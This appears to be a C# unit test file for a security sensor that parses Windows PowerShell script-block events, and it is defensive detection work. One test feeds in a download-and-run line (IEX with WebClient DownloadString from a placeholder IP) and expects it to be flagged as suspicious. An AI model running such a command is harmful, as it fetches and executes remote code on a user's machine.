using Secuvara.Sensor.Parsing;

namespace Secuvara.UnitTests.Parsing;

public sealed class WindowsPowerShellEventParserTests
{
    [Fact]
    public void A_download_and_run_script_is_reported()
    {
        var script = WindowsPowerShellEventParser.Parse(ScriptBlock(
            "IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.4/a.ps1')"))!;

        Assert.Equal(CollectedEventTypes.SuspiciousPowerShell, script.Type);
    }

    [Fact]
    public void An_ordinary_script_is_ignored() =>
        Assert.Null(WindowsPowerShellEventParser.Parse(ScriptBlock(
            "Get-Process | Where-Object { $_.CPU -gt 10 } | Sort-Object CPU")));

    [Fact]
    public void Other_records_are_ignored() =>
        Assert.Null(WindowsPowerShellEventParser.Parse("""
            <Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">
              <System><EventID>4103</EventID>
                <TimeCreated SystemTime="2026-12-24T19:40:00.0000000Z" /><EventRecordID>5</EventRecordID></System>
            </Event>
            """));

    private static string ScriptBlock(string text) => $"""
        <Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">
          <System>
            <EventID>4104</EventID>
            <TimeCreated SystemTime="2026-12-24T19:40:00.0000000Z" />
            <EventRecordID>9</EventRecordID>
          </System>
          <EventData>
            <Data Name="ScriptBlockText">{text}</Data>
            <Data Name="Path"></Data>
          </EventData>
        </Event>
        """;
}
